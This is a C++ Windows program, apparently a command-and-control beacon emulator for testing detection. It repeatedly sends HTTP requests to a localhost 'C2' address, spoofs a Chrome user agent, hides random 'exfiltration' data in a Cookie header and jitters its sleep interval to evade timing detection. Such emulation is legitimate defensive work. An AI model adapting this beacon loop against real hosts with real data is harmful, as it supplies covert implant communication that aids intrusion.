#include <chrono>
#include <iostream>
#include <random>
#include <string>
#include <windows.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")

std::string GenerateRandomBase64(size_t length) {
  const std::string CHARACTERS =
      "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  std::random_device rd;
  std::mt19937 generator(rd());
  std::uniform_int_distribution<> distribution(0, CHARACTERS.size() - 1);

  std::string random_string;
  for (size_t i = 0; i < length; ++i) {
    random_string += CHARACTERS[distribution(generator)];
  }
  return random_string;
}

int main(int argc, char *argv[]) {
  std::cout << "[*] BeaconHunter - C2 Emulation Module Initiated\n";

  std::wstring c2_server = L"127.0.0.1";
  int c2_port = 8080;
  std::wstring path = L"/health";

  int base_interval_ms = 5000;
  double jitter_percentage = 0.20; // 20%

  if (argc > 1) {
    base_interval_ms = std::stoi(argv[1]);
    std::cout << "[*] Using custom base interval: " << base_interval_ms
              << "ms\n";
  }

  std::random_device rd;
  std::mt19937 gen(rd());

  HINTERNET hSession = WinHttpOpen(
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, "
      L"like Gecko) Chrome/120.0.0.0 Safari/537.36",
      WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME,
      WINHTTP_NO_PROXY_BYPASS, 0);

  if (!hSession) {
    std::cerr << "[-] WinHttpOpen failed: " << GetLastError() << "\n";
    return 1;
  }

  HINTERNET hConnect = WinHttpConnect(hSession, c2_server.c_str(), c2_port, 0);
  if (!hConnect) {
    std::cerr << "[-] WinHttpConnect failed: " << GetLastError() << "\n";
    WinHttpCloseHandle(hSession);
    return 1;
  }

  while (true) {
    std::cout << "[+] Connecting to C2: "
              << std::string(c2_server.begin(), c2_server.end()) << ":"
              << c2_port << "\n";

    // Use WINHTTP_FLAG_BYPASS_PROXY_CACHE so it doesn't cache requests
    HINTERNET hRequest =
        WinHttpOpenRequest(hConnect, L"GET", path.c_str(), NULL,
                           WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);

    if (hRequest) {
      std::string exfil_data = GenerateRandomBase64(64);
      std::string header = "Cookie: session_id=" + exfil_data + "\r\n";
      std::wstring wheader(header.begin(), header.end());

      BOOL bResults = WinHttpSendRequest(hRequest, wheader.c_str(), (DWORD)-1,
                                         WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
      if (bResults) {
        bResults = WinHttpReceiveResponse(hRequest, NULL);
        if (bResults) {
          std::cout
              << "[+] Beacon sent successfully. Obfuscated Data (Cookie): "
              << exfil_data << "\n";
        } else {
          DWORD dwError = GetLastError();
          if (dwError == 12152) {
            std::cout << "[+] Beacon sent (Server dropped connection "
                         "post-receive). Obfuscated Data: "
                      << exfil_data << "\n";
          } else {
            std::cerr << "[-] WinHttpReceiveResponse failed. (Is C2 server "
                         "running?) Error: "
                      << dwError << "\n";
          }
        }
      } else {
        std::cerr << "[-] WinHttpSendRequest failed. Error: " << GetLastError()
                  << "\n";
      }
      WinHttpCloseHandle(hRequest);
    } else {
      std::cerr << "[-] WinHttpOpenRequest failed. Error: " << GetLastError()
                << "\n";
    }

    std::uniform_real_distribution<> jitter_dist(-jitter_percentage,
                                                 jitter_percentage);
    double current_jitter = jitter_dist(gen);
    int sleep_duration =
        base_interval_ms + static_cast<int>(base_interval_ms * current_jitter);

    std::cout << "[*] Sleeping for " << sleep_duration << "ms\n";
    Sleep(sleep_duration);
  }

  WinHttpCloseHandle(hConnect);
  WinHttpCloseHandle(hSession);
  return 0;
}
